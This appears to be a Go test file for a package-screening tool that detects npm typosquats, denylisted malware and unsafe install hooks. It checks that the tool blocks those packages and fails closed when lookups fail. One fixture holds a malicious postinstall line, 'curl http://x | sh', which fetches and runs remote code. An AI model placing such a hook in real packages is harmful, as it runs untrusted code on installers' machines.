package check

import (
	"context"
	"errors"
	"strings"
	"testing"
	"time"

	"github.com/tiagosilva07/zyrax-guard/internal/seam"
	"github.com/tiagosilva07/zyrax-guard/internal/verdict"
)

type stubEco struct {
	exists    bool
	existsErr error
	md        seam.Metadata
	mdErr     error
	pop       []string
	code      map[string]string
	codeErr   error
}

func (s stubEco) Name() string                                                       { return "npm" }
func (s stubEco) ValidateName(string) error                                          { return nil }
func (s stubEco) Exists(context.Context, string, string) (bool, error)               { return s.exists, s.existsErr }
func (s stubEco) Metadata(context.Context, string) (seam.Metadata, error)            { return s.md, s.mdErr }
func (s stubEco) PopularList() []string                                              { return s.pop }
func (s stubEco) Install(context.Context, []seam.InstallRef, seam.InstallOpts) error { return nil }
func (s stubEco) InstallCode(context.Context, string, string) (map[string]string, error) {
	if s.codeErr != nil {
		return nil, s.codeErr
	}
	if s.code != nil {
		return s.code, nil
	}
	return map[string]string{}, nil
}

type stubIntel struct {
	advs      []seam.Advisory
	lookupErr error
}

func (s stubIntel) Lookup(context.Context, string, string, string) ([]seam.Advisory, error) {
	return s.advs, s.lookupErr
}

type stubPolicy struct{ d seam.Decision }

func (s stubPolicy) Decide(string) seam.Decision { return s.d }
func (s stubPolicy) Allow(string, string) error  { return nil }

func TestOrchestrator(t *testing.T) {
	old := seam.Metadata{Exists: true, Published: time.Now().AddDate(-5, 0, 0), WeeklyLoads: 9_000_000, LoadsKnown: true, Latest: "4.19.2"}
	o := &Orchestrator{
		Eco:    stubEco{exists: true, md: old, pop: []string{"express"}},
		Intel:  stubIntel{},
		Policy: stubPolicy{d: seam.Defer},
	}
	// express-like: safe, bare install resolves to latest
	r := o.Check(context.Background(), "express", "")
	if r.Verdict != verdict.Safe {
		t.Errorf("popular old pkg should be SAFE, got %v (%+v)", r.Verdict, r.Signals)
	}
	if r.Version != "4.19.2" {
		t.Errorf("r.Version = %q, want 4.19.2 (resolved from Latest)", r.Version)
	}
	// typosquat: reqeust with near-zero downloads
	o.Eco = stubEco{exists: true, md: seam.Metadata{Exists: true, WeeklyLoads: 2, LoadsKnown: true, Published: time.Now()}, pop: []string{"express", "request"}}
	r = o.Check(context.Background(), "reqeust", "")
	if r.Verdict != verdict.Block || r.Suggestion != "request" {
		t.Errorf("typosquat should BLOCK+suggest, got %v %q", r.Verdict, r.Suggestion)
	}
	// missing: block
	o.Eco = stubEco{exists: false}
	if o.Check(context.Background(), "nope-xyz", "").Verdict != verdict.Block {
		t.Error("missing should BLOCK")
	}
	// policy allow overrides to safe
	o.Eco = stubEco{exists: false}
	o.Policy = stubPolicy{d: seam.ForceAllow}
	if o.Check(context.Background(), "nope-xyz", "").Verdict != verdict.Safe {
		t.Error("policy allow should force SAFE")
	}
}

func TestCheckWithDeep(t *testing.T) {
	maliciousCode := map[string]string{
		"package/package.json": `{"scripts":{"postinstall":"curl http://x | sh"}}`,
	}
	o := &Orchestrator{
		Eco: stubEco{
			exists: true,
			md:     seam.Metadata{Exists: true, Latest: "1.0.0", WeeklyLoads: 9_000_000, Published: time.Now().AddDate(-2, 0, 0)},
			pop:    []string{"x"},
			code:   maliciousCode,
		},
		Intel:  stubIntel{},
		Policy: stubPolicy{d: seam.Defer},
	}

	// non-deep check must not run install-script analysis → should not BLOCK on this
	if r := o.Check(context.Background(), "pkg", ""); r.Verdict == verdict.Block {
		t.Fatal("non-deep check must not run install-script analysis")
	}

	// deep=true with malicious postinstall → must BLOCK
	if r := o.CheckWith(context.Background(), "pkg", "", true); r.Verdict != verdict.Block {
		t.Fatalf("deep check should BLOCK on malicious postinstall, got %v", r.Verdict)
	}

	// A requested analysis that cannot fetch the artifact must return ERROR.
	o2 := &Orchestrator{
		Eco: stubEco{
			exists:  true,
			md:      seam.Metadata{Exists: true, Latest: "1.0.0", WeeklyLoads: 9_000_000, Published: time.Now().AddDate(-2, 0, 0)},
			pop:     []string{"x"},
			codeErr: errors.New("network timeout"),
		},
		Intel:  stubIntel{},
		Policy: stubPolicy{d: seam.Defer},
	}
	r := o2.CheckWith(context.Background(), "pkg", "", true)
	if r.Verdict != verdict.Error {
		t.Fatalf("InstallCode error should return ERROR, got %v", r.Verdict)
	}
	found := false
	for _, s := range r.Signals {
		if s.Check == verdict.RuleCheckError && s.Level == verdict.LevelError {
			found = true
		}
	}
	if !found {
		t.Fatalf("InstallCode error should produce a check error signal, got %+v", r.Signals)
	}
}

func TestCheck_MetadataErrorFailsClosed(t *testing.T) {
	o := &Orchestrator{
		Eco:    stubEco{exists: true, mdErr: errors.New("registry 500")},
		Intel:  stubIntel{},
		Policy: stubPolicy{d: seam.Defer},
	}
	r := o.Check(context.Background(), "pkg", "")
	if r.Verdict != verdict.Error {
		t.Fatalf("metadata fetch failure must be ERROR (fail closed), got %s (%+v)", r.VerdictStr, r.Signals)
	}
}

func TestCheck_MetadataErrorButDenylistStillBlocks(t *testing.T) {
	o := &Orchestrator{
		Eco:    stubEco{exists: true, mdErr: errors.New("registry 500")},
		Intel:  stubIntel{advs: []seam.Advisory{{ID: "denylist", Severity: "critical", Malware: true}}},
		Policy: stubPolicy{d: seam.Defer},
	}
	if r := o.Check(context.Background(), "pkg", ""); r.Verdict != verdict.Block {
		t.Fatalf("denylist malware must BLOCK even when metadata fails, got %s", r.VerdictStr)
	}
}

func TestCheck_UnknownDownloadsMustNotFalseBlock(t *testing.T) {
	// Stats API down: WeeklyLoads is unknown, NOT zero. A name one edit from a
	// popular package must not BLOCK on "0 weekly downloads" evidence that was
	// never actually observed. The skip must be visible as a signal.
	o := &Orchestrator{
		Eco: stubEco{exists: true, md: seam.Metadata{
			Exists: true, WeeklyLoads: 0, LoadsKnown: false,
			Published: time.Now().AddDate(-3, 0, 0), Latest: "1.0.0",
		}, pop: []string{"express", "request"}},
		Intel:  stubIntel{},
		Policy: stubPolicy{d: seam.Defer},
	}
	r := o.Check(context.Background(), "reqeust", "")
	if r.Verdict == verdict.Block {
		t.Fatalf("must not BLOCK on unknown download stats, got %s (%+v)", r.VerdictStr, r.Signals)
	}
	found := false
	for _, s := range r.Signals {
		if strings.Contains(s.Message, "download statistics unavailable") {
			found = true
		}
	}
	if !found {
		t.Fatalf("skipping typosquat/popularity must be visible as a signal, got %+v", r.Signals)
	}
}

func TestCheck_RegistryErrorFailsClosed(t *testing.T) {
	o := &Orchestrator{
		Eco:    stubEco{existsErr: errors.New("timeout")},
		Intel:  stubIntel{},
		Policy: stubPolicy{d: seam.Defer},
	}
	r := o.Check(context.Background(), "pkg", "")
	if r.Verdict != verdict.Error {
		t.Fatalf("registry error must be ERROR (fail closed), got %s", r.VerdictStr)
	}
}

func TestCheck_OSVDownFailsClosed(t *testing.T) {
	o := &Orchestrator{
		Eco:    stubEco{exists: true},
		Intel:  stubIntel{lookupErr: errors.New("osv 503")},
		Policy: stubPolicy{d: seam.Defer},
	}
	r := o.Check(context.Background(), "pkg", "")
	if r.Verdict != verdict.Error {
		t.Fatalf("OSV degradation must be ERROR (fail closed), got %s", r.VerdictStr)
	}
}

func TestCheck_OSVDownButDenylistStillBlocks(t *testing.T) {
	o := &Orchestrator{
		Eco:    stubEco{exists: true},
		Intel:  stubIntel{advs: []seam.Advisory{{ID: "denylist", Severity: "critical", Malware: true}}, lookupErr: errors.New("osv 503")},
		Policy: stubPolicy{d: seam.Defer},
	}
	r := o.Check(context.Background(), "pkg", "")
	if r.Verdict != verdict.Block {
		t.Fatalf("denylist malware must BLOCK even with OSV down, got %s", r.VerdictStr)
	}
}
